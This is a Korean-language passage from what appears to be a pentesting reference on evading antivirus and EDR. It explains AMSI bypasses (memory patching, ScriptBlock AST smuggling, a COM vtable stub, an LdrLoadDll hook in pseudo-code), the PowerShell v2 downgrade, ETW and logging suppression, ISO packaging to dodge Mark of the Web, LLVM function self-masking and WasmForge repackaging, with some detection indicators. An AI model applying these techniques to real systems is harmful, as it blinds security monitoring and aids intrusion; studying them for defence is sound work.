이 기법은 처음에 [@RastaMouse](https://twitter.com/_RastaMouse/)가 발견했으며, 사용자 입력을 검사하는 amsi.dll의 "AmsiScanBuffer" 함수 주소를 찾는 방식입니다. 그 주소를 E_INVALIDARG 코드를 반환하는 명령어로 덮어씁니다. 이렇게 하면 실제 검사 결과는 0이 반환되며, 이는 정상으로 판정됩니다.

> [!TIP]
> 자세한 설명은 [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/)을 참조하세요.

PowerShell에서 AMSI를 우회하는 데 사용되는 다른 기법도 많습니다. 자세히 알아보려면 [**이 페이지**](basic-powershell-for-pentesters/index.html#amsi-bypass)와 [**이 저장소**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell)를 확인하세요.

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>PowerShell ScriptBlock은 AST 노드 불일치를 통해 스크립트 블록을 숨길 수 있음

PowerShell `ScriptBlockAst`는 파싱된 한 블록의 **소스 범위**와 다른 블록의 **실행 가능한 `EndBlock`** 을 결합할 수 있습니다.<sup>[[58]](#references)[[59]](#references)</sup> AMSI와 스크립트 블록 로깅은 PowerShell이 대체된 문을 컴파일하는 동안 정상적인 범위를 수신할 수 있습니다.<sup>[[58]](#references)</sup> 위의 `amsi.dll` 패치와 달리, 이 방법은 AMSI를 수정하지 않습니다.<sup>[[58]](#references)</sup> 이 불일치는 조작된 스크립트 블록에만 적용되며, 프로세스에서 이후에 실행되는 스크립트에는 적용되지 않습니다.<sup>[[58]](#references)</sup>

다음의 무해한 예제는 이 불일치를 구성하고 결과를 호출합니다. 범위에는 `Hello`라고 표시되지만, 복사된 종료 블록은 대신 `World`를 실행합니다.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

공개된 PowerShell 코드 조각은 `$sb`를 구성하지만 이를 호출**하지는 않습니다** . 단독 예제에서 불일치를 보여 주려면 `& $sb`가 필요합니다. 사용되지 않는 `System.Net.WebClient` 초기화는 AST 메커니즘과 관련이 없습니다.<sup>[[59]](#references)[[60]](#references)</sup> 스크립트 블록 로깅에는 오해를 불러일으키는 텍스트가 기록될 수 있지만, 모듈 로깅으로는 실행되는 명령을 여전히 확인할 수 있습니다.<sup>[[58]](#references)[[60]](#references)</sup> 이는 로깅을 완전히 우회하는 방법이 아닙니다. 별도의 [PowerShell 모듈 및 cmdlet 확인 예제](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions)에는 다른 사전 요구 사항이 있습니다.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>`AmsiScanBuffer` 패치 대신 AMSI COM 검색 포인터 리디렉션

또 다른 프로세스 로컬 우회 방식은 `AmsiScanBuffer` 진입점을 그대로 둡니다. 보고된 64비트 .NET 로더에서는 CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`로 AMSI COM 객체를 생성합니다. `Marshal.GetIUnknownForObject()`는 인터페이스 포인터를 반환하며, 오프셋 `0x18`에 있는 해당 vtable 슬롯을 검색 호출 대상으로 사용합니다. 로더는 `Console.Clear()`의 네이티브 포인터를 작은 x64 스텁으로 패치하고, `VirtualProtect()`를 사용해 해당 vtable 항목을 스텁으로 변경한 다음 원래 페이지 보호를 복원합니다. 64비트 포인터 너비와 예상되는 COM 레이아웃이 모두 전제 조건입니다. 이 오프셋은 임의의 AMSI 인터페이스나 빌드에 적용되는 일반적인 값이 아닙니다. 앞서 관찰된 단계는 [서명된 AppDomainManager 사이드카 로딩](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget)과 [RESX 역직렬화](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)입니다.<sup>[[51]](#references)</sup>

관찰된 스텁 바이트는 `41 C7 00 01 00 00 00 33 C0 C3`입니다. 결과 포인터(`r8`)에 **1**을 쓰고 `eax`에 **0**을 반환합니다. 따라서 검색 결과가 `AMSI_RESULT_CLEAN`(0)이라는 보고된 주장은 `S_OK` 반환값과 출력 열거형 값을 혼동한 것입니다. 문서화된 `AMSI_RESULT` 순서에서 결과 **1**은 `AMSI_RESULT_NOT_DETECTED`입니다. 이는 여전히 탐지 임계값보다 낮습니다.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>amsi.dll 로드를 차단하여 AMSI 차단하기(LdrLoadDll 후킹)

AMSI는 현재 프로세스에 `amsi.dll`이 로드된 후에만 초기화됩니다. 견고하고 언어에 구애받지 않는 우회 방법은 `ntdll!LdrLoadDll`에 사용자 모드 후크를 설정해 요청된 모듈이 `amsi.dll`일 때 오류를 반환하도록 하는 것입니다. 그 결과 AMSI가 로드되지 않으며 해당 프로세스에서는 검색이 수행되지 않습니다.<sup>[[23]](#references)</sup>

구현 개요(x64 C/C++ 의사 코드):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
참고
- PowerShell, WScript/CScript, 사용자 지정 로더 등 AMSI를 로드하는 모든 경우에 작동합니다.
- 긴 명령줄 흔적을 피하려면 스크립트를 표준 입력으로 전달하는 방식(`PowerShell.exe -NoProfile -NonInteractive -Command -`)과 함께 사용하세요.
- LOLBins를 통해 실행되는 로더(예: `regsvr32`가 `DllRegisterServer`를 호출하는 경우)에서 사용된 사례가 있습니다.

**[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** 도구도 AMSI를 우회하는 스크립트를 생성합니다.
**[https://amsibypass.com/](https://amsibypass.com/)** 도구도 무작위로 생성된 사용자 정의 함수, 변수, 문자 표현을 사용해 서명을 회피하고 PowerShell 키워드의 대소문자를 무작위로 바꿔 서명 탐지를 피하는 AMSI 우회 스크립트를 생성합니다.

**탐지된 서명 제거**

현재 프로세스의 메모리에서 감지된 AMSI 시그니처를 제거하려면 **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** 및 **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** 와 같은 도구를 사용할 수 있습니다. 이 도구는 현재 프로세스의 메모리에서 AMSI 시그니처를 검색한 다음 NOP 명령어로 덮어써 메모리에서 사실상 제거합니다.

**AMSI를 사용하는 AV/EDR 제품**

AMSI를 사용하는 AV/EDR 제품 목록은 **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)** 에서 확인할 수 있습니다.

**PowerShell 버전 2 사용**
PowerShell 버전 2를 사용하면 AMSI가 로드되지 않으므로 AMSI 검사 없이 스크립트를 실행할 수 있습니다. 방법은 다음과 같습니다:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>PS 로깅

PowerShell 로깅은 시스템에서 실행된 모든 PowerShell 명령을 기록하는 기능입니다. 감사 및 문제 해결에 유용할 수 있지만, **탐지를 피하려는 공격자에게는 문제가 될 수도 있습니다**.

PowerShell 로깅을 우회하려면 다음 기법을 사용할 수 있습니다:

- **PowerShell 전사 및 모듈 로깅 비활성화**: 이 목적에는 [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs)와 같은 도구를 사용할 수 있습니다.
- **PowerShell 버전 2 사용**: PowerShell 버전 2를 사용하면 AMSI가 로드되지 않으므로 AMSI 검사 없이 스크립트를 실행할 수 있습니다. 방법은 다음과 같습니다: `powershell.exe -version 2`
- **비관리형 PowerShell 세션 사용**: [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell)을 사용하면 `powershell.exe`를 실행하지 않고 PowerShell을 호스팅할 수 있습니다(Cobalt Strike의 `powerpick`에서 사용하는 방식). 이 방법은 `powershell.exe` 프로세스에 직접 연결된 제어를 우회하지만, AMSI, 스크립트 블록 로깅 또는 다른 모든 PowerShell 방어 기능을 본질적으로 비활성화하지는 않습니다. 적용 범위는 런타임 및 호스트 구현에 따라 다릅니다.


## <span class="translation-source-anchor" id="obfuscation"></span>난독화

> [!TIP]
> 여러 난독화 기법은 데이터 암호화에 의존합니다. 암호화하면 바이너리의 엔트로피가 증가해 AV 및 EDR이 더 쉽게 탐지할 수 있습니다. 이 점에 유의하고, 민감하거나 숨겨야 하는 코드의 특정 부분에만 암호화를 적용하는 것이 좋습니다.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>ConfuserEx로 보호된 .NET 바이너리 디난독화

ConfuserEx 2(또는 상용 포크)를 사용하는 악성 코드를 분석할 때는 디컴파일러와 샌드박스를 차단하는 여러 보호 계층을 마주치는 경우가 많습니다.  아래 작업 흐름을 따르면 **거의 원본에 가까운 IL을 복원**할 수 있으며, 이후 dnSpy 또는 ILSpy와 같은 도구를 사용해 C#으로 디컴파일할 수 있습니다.<sup>[[10]](#references)</sup>

1.  변조 방지 제거 – ConfuserEx는 모든 *메서드 본문*을 암호화하고 *모듈* 정적 생성자(`<Module>.cctor`)에서 복호화합니다.  또한 PE 체크섬을 패치하므로 수정이 발생하면 바이너리가 충돌합니다.  **AntiTamperKiller**를 사용하여 암호화된 메타데이터 테이블을 찾고 XOR 키를 복구한 뒤 정리된 어셈블리를 다시 작성합니다:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   출력에는 6개의 변조 방지 매개변수(`key0-key3`, `nameHash`, `internKey`)가 포함되며, 이를 활용해 자체 언패커를 만들 수 있습니다.

2.  심볼 및 제어 흐름 복구 – *정리된* 파일을 **de4dot-cex** (ConfuserEx를 지원하는 de4dot 포크)에 입력합니다.
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   플래그:
     • `-p crx` – ConfuserEx 2 프로필 선택
     • de4dot은 제어 흐름 평탄화를 되돌리고, 원래 네임스페이스와 클래스 및 변수 이름을 복원하며, 상수 문자열을 복호화합니다.

3.  프록시 호출 제거 – ConfuserEx는 디컴파일을 더욱 어렵게 하기 위해 직접 메서드 호출을 경량 래퍼(일명 *프록시 호출*)로 대체합니다. **ProxyCall-Remover**로 제거합니다:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   이 단계를 거치면 불투명한 래퍼 함수(`Class8.smethod_10`, …) 대신 `Convert.FromBase64String`이나 `AES.Create()` 같은 일반적인 .NET API가 보여야 합니다.

4.  수동 정리 – 결과 바이너리를 dnSpy에서 실행하고, 큰 Base64 데이터나 `RijndaelManaged`/`TripleDESCryptoServiceProvider` 사용을 검색해 *실제* 페이로드를 찾습니다. 악성코드는 이를 TLV로 인코딩된 바이트 배열로 저장하고 `<Module>.byte_0` 내부에서 초기화하는 경우가 많습니다.

위 체인을 사용하면 악성 샘플을 실행할 **필요 없이** 실행 흐름을 복원할 수 있으므로 오프라인 워크스테이션에서 작업할 때 유용합니다.

> 🛈  ConfuserEx는 `ConfusedByAttribute`라는 사용자 지정 특성을 생성하며, 이를 IOC로 사용해 샘플을 자동으로 분류할 수 있습니다.

#### <span class="translation-source-anchor" id="one-liner"></span>한 줄 설명
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: C# 난독화 도구**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): 이 프로젝트는 [LLVM](http://www.llvm.org/) 컴파일 도구 모음의 오픈소스 포크를 제공하는 것을 목표로 합니다. 이를 통해 [코드 난독화](<http://en.wikipedia.org/wiki/Obfuscation_(software)>)와 변조 방지를 적용해 소프트웨어 보안을 강화할 수 있습니다.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator는 외부 도구를 사용하거나 컴파일러를 수정하지 않고도 `C++11/14` 언어를 사용해 컴파일 시점에 난독화된 코드를 생성하는 방법을 보여 줍니다.
- [**obfy**](https://github.com/fritzone/obfy): C++ 템플릿 메타프로그래밍 프레임워크로 생성한 난독화 연산 계층을 추가해 애플리케이션을 크랙하려는 사람의 작업을 조금 더 어렵게 만듭니다.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz는 .exe, .dll, .sys를 비롯한 다양한 PE 파일을 난독화할 수 있는 x64 바이너리 난독화 도구입니다.
- [**metame**](https://github.com/a0rtega/metame): Metame은 임의의 실행 파일을 위한 단순한 메타모픽 코드 엔진입니다.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator는 ROP(반환 지향 프로그래밍)를 사용해 LLVM 지원 언어의 코드를 세밀하게 난독화하는 프레임워크입니다. ROPfuscator는 일반 명령어를 ROP 체인으로 변환해 어셈블리 코드 수준에서 프로그램을 난독화하고, 정상적인 제어 흐름에 대한 우리의 직관을 무너뜨립니다.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt는 Nim으로 작성된 .NET PE 크립터입니다.
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor는 기존 EXE/DLL을 셸코드로 변환한 다음 로드할 수 있습니다.

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>LLVM 컴파일러 지원을 통한 함수별 자체 마스킹

수면 상태일 때만 임플란트 전체를 마스킹하는 대신, 수정된 LLVM X86 백엔드는 선택한 함수가 비활성 상태일 때 XOR로 마스킹된 상태를 유지할 수 있습니다. Function Peekaboo PoC는 `REG_`를 포함하는 디맹글링된 이름을 선택하고, 최종 기계어 코드 앞뒤에 위치 독립적인 진입/종료 스텁을 삽입하며, `.text`에 공유 마스킹 핸들러 하나를 출력합니다. 소스 수준 시그니처와 Windows x64 호출 규약은 그대로 유지됩니다.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>백엔드 제어 흐름 변환

이 변환은 **출력되는 모든 반환 명령**을 대상으로 하고 정확한 x86 레이아웃을 알아야 하므로, 명령어 선택과 최적화가 끝난 뒤에 수행해야 합니다. 출력 전 `MachineFunctionPass`가 마지막 `MachineInstr::isReturn()`을 찾아 삭제합니다. 그러면 최종 경로가 추가된 에필로그로 자연스럽게 이어집니다. 그보다 앞선 반환 명령은 `JMP_1 handler`로 대체합니다. 각 반환 명령 앞에 있는 컴파일러 생성 스택/프레임 정리 코드는 유지하고, 반환 명령 자체만 다른 곳으로 분기시키세요.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()`와 `emitFunctionBodyEnd()`는 함수별 스텁을 내보내고, `emitEndOfAsmFile()`은 핸들러를 내보냅니다. 방출 단계 간에 공유되는 심벌을 사용하면 프롤로그의 분기 대상이 나중에 나오는 에필로그가 될 수 있습니다. 수동으로 근거리 `je`를 내보낼 때는 `0F 84` 뒤에 4바이트 MC 식 `target - address_after_je`를 씁니다. 핸들러를 호출하거나 핸들러로 점프하는 명령은 `MCInst` 객체(`CALL64pcrel32` 및 `JMP_1`)로 대신 내보낼 수 있습니다. 선택되지 않은 함수에 아무 변경도 하지 않은 패스는 `false`를 반환해야 합니다. PoC는 이 경로에서 잘못하여 `true`를 반환합니다.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>메타데이터 및 CRT 이전 초기화

PoC는 XOR 키와 로더가 재배치한 함수 포인터 및 런타임 길이를 담은 16바이트 레코드를 `.funcmeta`에 배치합니다. C 필드는 `uint32_t`이지만, 핸들러는 레코드 오프셋 `+8`에서 QWORD를 읽어 길이와 패딩을 함께 사용하고, 레코드마다 `0x10`씩 이동합니다. PE 섹션 이름은 8바이트만 차지하므로 런타임 조회에서는 `.funcmet`을 찾습니다. 외부 패처는 실행 가능한 `.stub`을 추가하고, 이전 진입점 RVA를 스텁에 저장한 다음 `AddressOfEntryPoint`를 변경합니다. PIC 스텁은 `gs:[0x60]` → `[PEB+0x10]`에서 이미지 베이스를 가져와, PE32+ 임포트를 순회해 이미 임포트된 `VirtualProtect`를 확인하고 CRT 전에 실행됩니다.<sup>[[38]](#references)[[39]](#references)</sup>

초기화 과정에서는 `gs:[0xE8]`에 센티널을 설정하고 모든 메타데이터 함수를 호출합니다. 항상 읽을 수 있는 프롤로그는 함수 시작 주소를 `gs:[0xF0]`에 기록하고, 센티널을 확인한 뒤 아직 암호화되지 않은 본문을 건너뜁니다. 그런 다음 에필로그에서 `call handler`를 사용합니다. 핸들러가 레지스터 13개(`0x68`바이트)를 저장하면 `[rsp+0x68]`에 있는 반환 주소가 변환된 함수의 끝 주소이므로, `end - start`를 메타데이터 레코드에 기록할 수 있습니다. 모든 본문을 마스킹한 뒤 스텁은 센티널을 지우고 `ImageBase + original_entry_point_RVA`로 점프합니다.<sup>[[38]](#references)[[39]](#references)</sup>

일반적인 호출에서는 프롤로그가 동일한 대칭 핸들러를 호출해 본문을 디코딩합니다. 마지막 경로는 덧붙인 에필로그로 이어지고, 그보다 앞선 모든 반환은 공유 핸들러로 곧바로 점프합니다. 일반 에필로그에서도 `call`이 아니라 `jmp handler`를 사용하므로, 다시 마스킹한 뒤 핸들러의 `ret`가 원래 호출자의 반환 주소를 소비하고 함수 결과를 `RAX`에 보존합니다.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>마스킹 기본 연산 및 분석 지표

핸들러는 현재 레코드를 찾고, 고정된 노출 프롤로그(이 빌드에서는 `0x46`바이트)를 건너뛴 다음 나머지 부분의 권한을 `PAGE_EXECUTE_READWRITE`로 바꾸고, 바이트 단위로 하위 키 바이트와 XOR 연산을 한 뒤 `PAGE_EXECUTE_READ`로 설정합니다. 따라서 같은 루프가 진입 시 디코딩하고 정상적인 종료 시마다 인코딩합니다.<sup>[[38]](#references)[[39]](#references)</sup>

이 설계에서 강력한 지표는 다음과 같습니다.<sup>[[38]](#references)[[39]](#references)</sup>

- 실행 가능한 `.stub` 내부의 진입점과 키 및 재배치된 `.text` 포인터를 담은 `.funcmet` 섹션;
- CRT 이전의 PEB, 임포트 테이블 및 섹션 테이블 파싱과 그 뒤 각 메타데이터 포인터를 통한 호출;
- 동일한 `call`/`pop` PIC 프롤로그와 하나의 핸들러로 리디렉션되는 다수의 반환 지점;
- `gs:[0xE8]`, `gs:[0xF0]`, `gs:[0xF8]`에 기록한 뒤, 반복적인 `VirtualProtect` 전환과 이미지 기반 실행 페이지에 대한 바이트 단위 XOR 쓰기를 수행합니다.

이는 메모리 스캐너 회피이지 암호화 보호가 아닙니다. 패치된 파일에는 여전히 원래의 평문 본문이 들어 있으며, 디버거에서 `VirtualProtect`나 XOR 루프에 중단점을 설정해 활성 함수를 덤프할 수 있습니다. 단일 바이트 XOR, 읽을 수 있는 메타데이터, 고정된 `0x46` 경계 덕분에 오프라인 복구도 간단합니다.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> PoC의 TEB 슬롯은 스레드별이지만 수정된 코드 페이지는 프로세스 전체에 적용됩니다. 따라서 동시 또는 재귀 호출이 발생하면 다른 호출이 실행 중인 동안 명령어가 다시 토글될 수 있으며, 예외와 비지역 종료로 인해 재암호화가 건너뛰어질 수도 있습니다. 견고한 구현에서는 전환을 동기화하고, `lpflOldProtect`를 통해 반환된 실제 보호 속성을 복원하며, 하드코딩된 스텁 길이를 피해야 합니다. 또한 x64 스택 정렬을 고려해 `call` 및 `jmp` 경로를 모두 점검하고, 실행 가능한 바이트를 다시 쓴 뒤 `FlushInstructionCache`를 호출해야 합니다. Microsoft는 실행 코드가 수정될 때 명령어 캐시의 일관성을 유지할 책임이 호출자에게 있음을 명시합니다.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen 및 MoTW

인터넷에서 일부 실행 파일을 다운로드해 실행할 때 이 화면을 본 적이 있을 것입니다.

Microsoft Defender SmartScreen은 최종 사용자가 잠재적으로 악의적인 애플리케이션을 실행하지 않도록 보호하기 위한 보안 메커니즘입니다.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen은 주로 평판 기반 방식으로 작동합니다. 즉, 자주 다운로드되지 않는 애플리케이션은 SmartScreen을 작동시켜 최종 사용자에게 경고를 표시하고 파일 실행을 차단합니다(다만 ‘자세한 정보’ → ‘그래도 실행’을 클릭하면 파일을 실행할 수 있습니다).

**MoTW** (웹 표시(Mark of The Web))는 [NTFS 대체 데이터 스트림](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>)으로, 이름은 Zone.Identifier입니다. 인터넷에서 파일을 다운로드하면 다운로드한 URL과 함께 자동으로 생성됩니다.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>인터넷에서 다운로드한 파일의 Zone.Identifier ADS 확인.</p></figcaption></figure>

> [!TIP]
> **신뢰할 수 있는** 서명 인증서로 서명된 실행 파일은 **SmartScreen을 작동시키지 않습니다**.

페이로드에 웹 표시(Mark of The Web)가 붙지 않도록 하는 매우 효과적인 방법은 ISO와 같은 컨테이너 안에 넣는 것입니다. 이는 웹 표시(MOTW)를 **NTFS가 아닌** 볼륨에는 적용할 수 **없기** 때문입니다.

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/)는 웹 표시를 회피하기 위해 페이로드를 출력 컨테이너에 패키징하는 도구입니다.

사용 예:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

다음은 [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)를 사용해 페이로드를 ISO 파일에 패키징하여 SmartScreen을 우회하는 데모입니다.

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Windows 이벤트 추적(Event Tracing for Windows, ETW)은 애플리케이션과 시스템 구성 요소가 **이벤트를 기록**할 수 있게 해 주는 강력한 Windows 로깅 메커니즘입니다. 하지만 보안 제품이 악의적인 활동을 모니터링하고 탐지하는 데도 사용할 수 있습니다.

AMSI를 비활성화(우회)하는 것과 마찬가지로, 사용자 공간 프로세스의 **`EtwEventWrite`** 함수가 어떤 이벤트도 기록하지 않고 즉시 반환하도록 만들 수도 있습니다. 이를 위해 메모리에서 함수를 패치해 즉시 반환하도록 하며, 해당 프로세스의 ETW 로깅을 사실상 비활성화합니다.

자세한 내용은 **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) 및 [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)** 에서 확인할 수 있습니다.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>C# 어셈블리 리플렉션

C# 바이너리를 메모리에서 로드하는 방법은 오래전부터 알려져 왔으며, AV에 탐지되지 않고 포스트 익스플로잇 도구를 실행하는 데 여전히 매우 효과적인 방법입니다.

페이로드가 디스크에 접근하지 않고 메모리에 직접 로드되므로, 전체 프로세스에서 AMSI 패치만 신경 쓰면 됩니다.

대부분의 C2 프레임워크(sliver, Covenant, metasploit, CobaltStrike, Havoc 등)는 이미 C# 어셈블리를 메모리에서 직접 실행하는 기능을 제공하지만, 실행 방법은 여러 가지입니다.

- **포크\&실행**

이 방법은 **새 희생 프로세스를 생성**하고, 해당 프로세스에 익스플로잇 후 악성 코드를 주입해 실행한 다음, 작업이 끝나면 새 프로세스를 종료하는 방식입니다. 이 방법에는 장점과 단점이 모두 있습니다. Fork and Run 방식의 장점은 Beacon 임플란트 프로세스 **외부에서** 실행이 이루어진다는 점입니다. 즉, 포스트 익스플로잇 작업 중 문제가 생기거나 탐지되더라도 **임플란트가 살아남을** **가능성이 훨씬 더 큽니다** . 단점은 **행위 기반 탐지**에 **걸릴 가능성이 더 높다**는 것입니다.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **인라인**

익스플로잇 후 악성 코드를 **자체 프로세스에** 주입하는 방식입니다. 이렇게 하면 새 프로세스를 만들고 AV 검사를 받게 할 필요가 없지만, 페이로드 실행에 문제가 생기면 프로세스가 충돌해 **비콘을 잃을** **가능성이 훨씬 높습니다.**

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> C# 어셈블리 로드에 대해 자세히 알아보려면 이 글을 확인하세요. [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) 그리고 이들의 InlineExecute-Assembly BOF도 확인하세요([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly)).

PowerShell에서도 C# 어셈블리를 **로드할 수 있습니다.** [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader)와 [S3cur3th1sSh1t의 동영상](https://www.youtube.com/watch?v=oe11Q-3Akuk)을 확인하세요.

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>.NET 도구의 NativeAOT WebAssembly 재패키징(WasmForge)

일반적인 `execute-assembly` 기법은 식별 가능한 MSIL을 유지하며 결국 CLR을 초기화합니다. **WasmForge**는 대신 실행 기반을 바꿉니다. C# 프로젝트를 실험적인 NativeAOT-LLVM WASI 대상으로 마이그레이션하고, 미리 WebAssembly로 컴파일한 다음, 해당 모듈을 Wazero 기반 Windows PE 호스트에 포함합니다. 결과 프로세스는 대상의 CLR, JIT 또는 `dotnet` 호스트를 필요로 하지 않으므로, 관리형 어셈블리 이름, CLR 로드, AMSI 또는 .NET ETW만을 기준으로 하는 규칙은 직접적인 가시성을 잃습니다. 이는 권한 경계를 우회하는 방법이 아니라 회피/패키징 기법입니다. 게스트는 원래 도구의 권한과 관찰 가능한 OS 동작을 그대로 유지합니다.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>C# 프로젝트 빌드

권장 빌드 경로는 프로젝트의 Docker 환경입니다. 이 환경에는 .NET 10 SDK, NativeAOT-LLVM 워크로드, WASI SDK 24.0, 링커 및 서명 종속성이 포함되어 있습니다. `.csproj` 파일은 자동 감지됩니다. 한 번의 빌드로 마이그레이션, 호환성 패치, WASM 컴파일, PE 위조 및 서명을 수행합니다.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

문제 해결이나 생성된 코드 검토를 위해 다음 단계로 프로세스를 나누세요: `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm`, 마지막으로 `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. 또한 빌드 이미지에서는 `wasm-component-ld` 래퍼를 사용해 WASI Preview 2 구성 요소 인코딩을 피하고, 임베디드 런타임이 기대하는 일반 모듈을 생성합니다.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>wasm32 C#과 x64 Win32 연결

